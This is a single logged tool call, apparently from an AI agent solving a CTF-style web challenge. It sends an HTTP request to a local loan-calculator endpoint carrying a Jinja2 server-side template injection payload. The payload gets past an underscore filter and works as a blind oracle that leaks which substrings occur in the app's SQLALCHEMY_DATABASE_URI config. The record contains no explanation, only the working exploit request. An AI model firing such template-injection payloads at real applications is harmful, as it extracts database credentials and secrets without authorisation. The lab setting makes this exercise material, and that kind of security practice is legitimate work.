# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s; multi-digit prefix before 49 indicates which substrings are present; plain 49 means none matched","directly_call_identifier":"uri_value_multisubstr_oracle","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":"Cookie: session=eyJ1c2VyX2lkIjoxfQ.aqS8ow.MFKenfJosUgCMZ62e8aVhlBEWAI","https":"auto","keyword":"loan_principal","method":"GET","query-params":"principal={%set u='%c'%95%}{%set val='%(' ~ 'SQLALCHEMY' ~ u ~ 'DATABASE' ~ u ~ 'URI)s' % config%}{%if 'mysql' in (val ~ '')%}{%print(1)%}{%endif%}{%if 'test' in (val ~ '')%}{%print(2)%}{%endif%}{%if 'host' in (val ~ '')%}{%print(3)%}{%endif%}{%if 'admin' in (val ~ '')%}{%print(4)%}{%endif%}{%if 'db' in (val ~ '')%}{%print(5)%}{%endif%}{%if 'user' in (val ~ '')%}{%print(6)%}{%endif%}{%if 'DASCTF' in (val ~ '')%}{%print(7)%}{%endif%}{%if 'ctf' in (val ~ '')%}{%print(8)%}{%endif%}{%print(7*7)%}\u0026payment=212.47\u0026term=60","redirect-times":0,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32848/total_loan_payments"}}
```

